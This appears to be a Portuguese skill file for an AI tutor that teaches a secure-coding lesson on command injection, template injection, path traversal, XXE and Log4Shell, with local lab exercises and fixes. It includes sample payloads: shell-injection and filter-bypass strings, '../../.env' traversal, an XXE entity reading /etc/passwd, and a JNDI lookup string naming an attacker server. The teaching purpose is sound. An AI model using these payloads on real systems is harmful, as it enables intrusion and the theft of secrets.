---
name: aula-6-2
description: Aula 6.2, injeção de comando, de template e eval, path traversal e XXE, os casos em que o servidor executa, abre ou resolve algo nomeado pelo usuário, com Log4Shell como o extremo de dado que vira busca. Carregue apenas quando o estado indicar esta aula.
user-invocable: false
---

# Aula 6.2: Comando, template, caminho e XML

**Goal:** o aluno reconhece no próprio código os pontos em que o servidor executa, abre ou resolve algo que o usuário nomeou (shell, template, `eval`, caminho de arquivo, entidade XML), corrige cada um pelo mecanismo e não por lista negra (`execFile` com argumentos em lista, template fixo, caminho resolvido e contido ou ID, parser sem DTD) e sabe achar XML onde ninguém escolheu XML.

Contexto para discorrer, do seu jeito: é a 6.1 com outros interpretadores. Comece pelo shell. `exec(\`ping -c 2 ${host}\`)` não roda o `ping`: roda `/bin/sh -c` com a string inteira, e para o shell `;`, `&&`, `|`, `$()`, crase e quebra de linha são gramática. `execFile('ping', ['-c', '2', host])` e `spawn` sem `shell: true` chamam o binário direto, e `; cat /etc/passwd` vira só um host inválido. Lista negra de caracteres perde sempre: `${IFS}` no lugar do espaço, `%0a` no lugar do `;`, `$(...)`; o PayloadsAllTheThings tem páginas disso. Sem shell ainda sobra a injeção de argumento: valor que começa com `-` vira opção do programa (`git`, `curl`, `tar` e outros têm opções que escrevem arquivo ou executam comando). A defesa é recusar valor que começa com `-`, pôr `--` antes dos valores quando o programa o trata como fim das opções (o `git` trata; nem todo programa trata, confira na documentação dele) e, melhor, não chamar binário: o Node tem `dns`, `net` e bibliotecas para quase tudo que se fazia com `exec`.

Template e execução dinâmica. Template é programa. Renderizar dado dentro de um template fixo é seguro; compilar texto do usuário como template não é. O teste clássico é mandar uma conta na sintaxe do motor e ver se volta `49`: `{{7*7}}` no Nunjucks (e no Jinja e no Twig), `<%= 7*7 %>` no EJS, `#{7*7}` no Pug. Uma sonda só não basta: `{{7*7}}` sair intacto diz apenas que o motor não é desses. Em motores JavaScript como Nunjucks, Pug ou EJS, a expressão alcança o construtor de `Function`, e de ler variável se chega a executar comando no servidor. Onde isso aparece num SaaS: "personalize o e-mail de confirmação da sua loja", "monte a mensagem do WhatsApp com variáveis". A saída é substituição simples de uma lista fixa de variáveis, ou um motor feito para template de terceiro (Liquid é o exemplo clássico) com limites. Há também a injeção nas opções: passar `req.query` inteiro como objeto de render no EJS 3.1.6 dava execução de comando (CVE-2022-29078). A família do `eval`: `eval`, `new Function`, `setTimeout` com string; "regra de desconto configurável" vira interpretador de expressões com gramática pequena, não `eval`. O módulo `vm` do Node não é fronteira (a documentação diz que não é mecanismo de segurança), e código gerado por LLM fica para a 9.5.

Path traversal. `path.join(PASTA, nome)` normaliza `..`, não contém: `../../.env` sai da pasta. `path.resolve` com entrada absoluta ignora a base. Variantes: `%2e%2e%2f`, codificação dupla (`%252e`) quando algo decodifica duas vezes, `..\` no Windows, e `....//`, que vira `../` depois que um filtro remove `../` uma vez. Correção: resolver (`path.resolve`, e `fs.realpath` se houver link simbólico) e conferir que o resultado começa com `PASTA + path.sep`; melhor ainda, não aceitar caminho: o cliente manda um ID e o banco diz qual arquivo é. O alvo do atacante é `.env`, `/proc/self/environ` (as variáveis do processo, inclusive chaves) e o código. O mesmo erro volta ao extrair um zip (Zip Slip, na 6.4).

XXE. XML pode declarar entidades no DTD, e uma entidade externa (`<!ENTITY x SYSTEM "file:///etc/passwd">`) faz o parser ler um arquivo e colar o conteúdo onde `&x;` aparece. Com `http://` em vez de `file://`, é SSRF (6.3). Sem eco, há XXE cega por entidade de parâmetro e DTD externo; e mesmo sem entidade externa, entidade que se expande em entidade derruba o processo (billion laughs). O XML que ninguém escolheu: SVG (é XML, e o servidor que rasteriza o logo o parseia), `.xlsx` e `.docx` (zip de XMLs), NF-e, SAML (4.4). Em Node, os parsers mais usados escritos em JavaScript não buscam entidade externa; o risco aparece ao ligar a substituição de entidades num binding da libxml2 (`noent: true`) ou quando o arquivo vai para uma ferramenta em Java, Python ou um conversor de documento. Regra: DTD e entidades externas desligados em todo parser, e dependência de XML conferida.

Log4Shell fecha: um logger tratava `${jndi:ldap://...}` dentro da mensagem como busca, e qualquer campo logado virava execução. Quem bloqueava a saída de rede do servidor (6.3) não carregou a classe remota, embora um `${env:...}` no nome de host ainda vazasse segredo pela consulta DNS.

Sala e oficina. A 6.1 (canal misturado) e a 4.4 (SAML) já foram dadas: referencie. Fica para depois: SSRF (6.3), upload e SVG servido (6.4), deserialização (6.5), código gerado por LLM (9.5), inventário de dependências (8.3).

## Marcos

`node .claude/scripts/trilha.js milestone 6.2 <id>`:

- `shell`: ele sabe por que `exec` com string é shell e `execFile` com lista não, e o que sobra sem shell. *Conceito:* você trocou `exec` por `execFile('git', ['clone', url, destino])`, com `url` vinda do cliente; ainda há injeção? Caça quem acha que tirar o shell elimina a injeção e esquece o valor que começa com `-`.
- `ssti-e-eval`: ele distingue dado dentro do template de texto compilado como template, e troca `eval` por um interpretador limitado.
- `traversal`: ele contém o caminho resolvido ou troca nome por ID. *Previsão, antes:* a rota faz `readFile(path.join(PASTA, nome))` e, antes, remove toda ocorrência de `../` do nome, uma vez; o que `....//....//.env` vira? Caça quem acha que filtrar a sequência resolve.
- `xxe`: ele acha XML onde ninguém escolheu XML e desliga DTD e entidades. *Aplicação:* um cliente quer importar o catálogo por planilha `.xlsx` e outro por NF-e; onde está o XML em cada caso e o que você confere na biblioteca antes de aceitar? Caça quem não vê XML em arquivo que não termina em `.xml`.
- `log4shell`: ele conta o caso como dado que vira busca e sabe que bloquear a saída de rede cortou parte do ataque.

## Caso real

Log4Shell (CVE-2021-44228, dez. 2021). No Log4j 2, das versões 2.0-beta9 a 2.14.1, a substituição de lookups nas mensagens de log aceitava `${jndi:ldap://servidor-do-atacante/a}`: bastava o texto chegar a qualquer campo logado (User-Agent, nome de usuário, mensagem de chat) para o servidor buscar e executar código remoto, sem autenticação. A CISA tratou como exploração ativa e disseminada, e o trabalho mais longo foi descobrir onde havia Log4j (fonte no `referencias.md`). Lição: qualquer componente que interpreta o dado que recebe é um interpretador, mesmo o logger; e inventário de dependências (8.3) é o que responde "estou exposto?".

## Laboratório

Na oficina, outra janela, alvos locais.

1. vulnerable-node pelo kit da oficina, na rede `lab` (este lab dá execução de comando no contêiner, e ele não pode ter saída). Lab 16: injete um segundo comando na ferramenta de ping. Lab 15: leia um arquivo fora da pasta de imagens.
2. Corrija: `execFile` com argumentos em lista (ou sem binário nenhum) e o caminho resolvido conferido contra a pasta, ou ID no lugar do nome. Reconstrua e repita os payloads; `npm run verify:fixes` (com `APP_URL` no endereço do kit) diz `PASS` em `15-path-traversal` e `16-command-injection`.
3. Escolha no PayloadsAllTheThings (página Command Injection) um payload que furaria uma lista negra de `;`, `&` e `|`, e explique por que a sua correção não depende de lista.
4. PortSwigger: lab "Exploiting XXE via image file upload" (SVG com entidade externa).
5. Opcional: lição de XXE do WebGoat, ou, no Balcão, a importação de catálogo por planilha.

Passa se os payloads de antes falham, o payload escolhido contornaria uma lista negra mas não a correção, e o lab de XXE está resolvido.

Próxima: 6.3, SSRF.
